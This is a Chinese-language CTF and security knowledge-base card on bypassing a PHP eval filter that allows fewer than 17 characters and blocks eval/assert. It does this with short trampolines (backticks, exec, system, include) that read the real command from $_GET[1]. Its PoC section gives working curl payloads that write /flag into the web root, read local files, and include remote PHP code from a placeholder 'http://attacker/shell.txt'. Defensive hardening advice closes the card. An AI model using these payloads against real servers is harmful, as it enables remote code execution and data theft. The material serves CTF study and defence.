---
id: web-php-rce-eval-length-limit-superglobal-trampoline
title: eval 长度上限 17 的超短 trampoline：反引号/exec/include 把命令与代码源外置到 $_GET
type: scenario
domain: web
path: web/php/rce
technique: php-eval-length-limit-superglobal-trampoline
tags:
- php
- rce
- eval
- length-limit
- superglobal
- backtick
- include
- rfi
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V981
  verified_at: '2026-11-20T23:34:19+08:00'
  notes: 已对照原文核对：strlen<17 与 eval/assert 关键字过滤下的反引号/exec/include 超短 trampoline 与原文一致；payload 字节数（反引号 10、exec 14、include 15、system 16、usort 15）逐一复核正确；未对真实目标验证。
url: /docs/web/php/rce/web-php-rce-eval-length-limit-superglobal-trampoline/
draft: false
kb_aliases:
- strlen < 17 绕过
- $_GET[1] 反引号执行
- include$_GET[1]
- eval 长度限制绕过
- 超短 payload 外置命令
- 17 字符 eval
---

## 一句话结论

当 `eval($param)` 前只检查 `strlen($param) < 17` 并屏蔽 `eval`/`assert` 关键字时，长度限制并不能阻止 RCE：提交 10–16 字符的 `` `$_GET[1]` ``、`exec($_GET[1])`、`system($_GET[1])` 或 `include$_GET[1]`，真正的命令/文件路径/代码由另一个 GET 参数提供，长度不受限制；`include$_GET[1]` 还能在 15 字符内直接读出本地文件内容或（`allow_url_include=On` 时）包含远程 PHP 代码执行。

## 原理

- **长度检查量错了对象**：`strlen` 只统计被 eval 的外层 payload，`$_GET` 里其他参数的值不计入。payload 只承担“把数据源指过去”的 trampoline 角色，实际命令/代码放在 `1=` 参数里，可以任意长。
- **反引号/exec 执行命令**：`` `$_GET[1]` `` 只有 10 字节（`$`,`_`,`G`,`E`,`T`,`[`,`1`,`]` 共 8 字符加两个反引号），eval 后反引号等价 `shell_exec($_GET[1])` 执行任意系统命令；`exec($_GET[1])` 为 14 字节。注意 eval 丢弃表达式返回值，这两种写法默认无回显，需要命令内部把结果写到 Web 目录、或走 DNS/HTTP 外带。
- **include 是最短的“读文件 + 执行”构造**：`include` 是语言结构，`include$_GET[1]` 不写空格/括号只有 15 字节。PHP 包含文本文件时，文件里 PHP 标签之外的内容会被原样输出，因此 `1=/flag` 就能读出 flag；`1=/var/log/nginx/access.log`、session 文件等含 attacker 可控内容（PHP 代码）的本地文件可进一步执行代码。若 `allow_url_include=On`（并开启 `allow_url_fopen`），`1=http://attacker/shell.txt` 直接包含远程 PHP 代码。
- **关键字过滤拦不住**：检查只针对 `eval`、`assert` 子串，`$_GET[1]`、`exec`、`include` 都不含这两个词；`strlen` 也不限制其他参数。
- **为什么可行**：安全控制把“payload 长度”当成“能力上限”，但 PHP 的超全局变量与语言结构允许把真正载荷放在过滤范围之外；只要目标还允许反引号/exec/include 之一，短 payload 就足够。
- **边界**：`disable_functions` 禁用 `shell_exec` 时反引号同时失效；`exec`/`system` 可被单独禁用。`include` 受 `open_basedir`、`allow_url_include`（RFI）限制；包含损坏的日志/二进制文件可能报错但不影响已输出的内容。`strlen` 按字节计，中文/多字节内容更容易超限，payload 需保持纯 ASCII。

## 触发条件

- 存在 `eval($param)`，且 `$param` 来自 `$_REQUEST`/`$_POST`/`$_GET`，前置校验类似 `strlen($param) < 17 && stripos($param,'eval') === false && stripos($param,'assert') === false`。
- 反引号路径：`disable_functions` 未包含 `shell_exec`（以及未用 `eval` 的其他限制）。
- include 路径：`open_basedir` 未限制目标路径；读本地文件不需要 `allow_url_include`；RFI/远程代码执行需要 `allow_url_include=On` 且 `allow_url_fopen=On`，PHP 7.4+ 中 `allow_url_include` 已弃用但老环境常见。
- 攻击者能控制至少一个额外的 GET/POST 参数（绝大多数应用都满足）。

## 利用步骤

1. 确认 eval 入口、长度上限与关键字黑名单；用 `phpinfo();`（10 字节，不含 eval/assert）之类短语句验证 eval 生效。
2. 命令执行：提交 `param=`$_GET[1]``，`1=cat /flag > /var/www/html/o.txt`；再访问 `/o.txt` 取回输出（无回显，必须自带落盘/外带）。
3. 文件包含：提交 `param=include$_GET[1]`，`1=/flag` 直接读文件；或 `1=http://attacker/shell.txt` 加载远程 PHP 代码。
4. 若 `shell_exec`/`exec` 被禁而 include 可用，优先走 include；反之亦然。

## PoC

```bash
# 1) 反引号命令执行（无回显，先写 Web 目录再取回）
curl -G 'http://target/' \
  --data-urlencode 'param=`$_GET[1]`' \
  --data-urlencode '1=cat /flag > /var/www/html/o.txt'
curl 'http://target/o.txt'

# 2) include 直接输出本地文件内容（15 字节 payload）
curl -G 'http://target/' \
  --data-urlencode 'param=include$_GET[1]' \
  --data-urlencode '1=/flag'

# 3) allow_url_include=On 时包含远程 PHP 代码
curl -G 'http://target/' \
  --data-urlencode 'param=include$_GET[1]' \
  --data-urlencode '1=http://attacker/shell.txt'
```

## 变体与关联

- **等其他长度**：`system($_GET[1])` 为 16 字节，同样满足 `< 17`；`exec($_GET[1])` 14 字节；`usort(...$_GET)` 15 字节（单独的 spread + create_function 卡 [[web-php-rce-eval-usort-spread-create-function-injection]]）。
- **多请求 file_put_contents 追加**：该思路在 16 字节内只能用未定义常量当文件名/内容（如 `$_GET[1](N,P,8)` 每次只能追加固定单字符），无法直接写入任意 shell 内容，需要额外的变量展开/数据通道才成立，不能当作已打通的链使用。
- **与关键词过滤绕过卡的区别**：[[web-php-rce-eval-var-dump-superglobal-variable-function]] 的触发是 `eval("var_dump($input)")` + 危险函数关键字过滤，payload 为 `$_GET[1]($_GET[2])`；本卡的约束是长度上限与 eval/assert 关键字，机制是用语言结构/超全局做 trampoline。
- **相关**：RFI 通用原理见 [[web-php-file-inclusion-rfi-http-include-rce]]；命令长度限制的另一类绕过见 [[web-php-rce-four-char-command-length-bypass]]。

## 检测与防御

- 长度上限、关键字黑名单都不是安全边界；禁止 `eval`，改为固定动作 + 白名单参数。
- `disable_functions` 同时禁用 `shell_exec`、`exec`、`system`、`passthru`、`popen`、`proc_open`；关闭 `allow_url_include`，设置 `open_basedir`。
- 审计中关注：极短的 eval payload、参数值中出现反引号/`include`/`$_GET`、以及同一请求里“短参数 + 长命令参数”的组合。
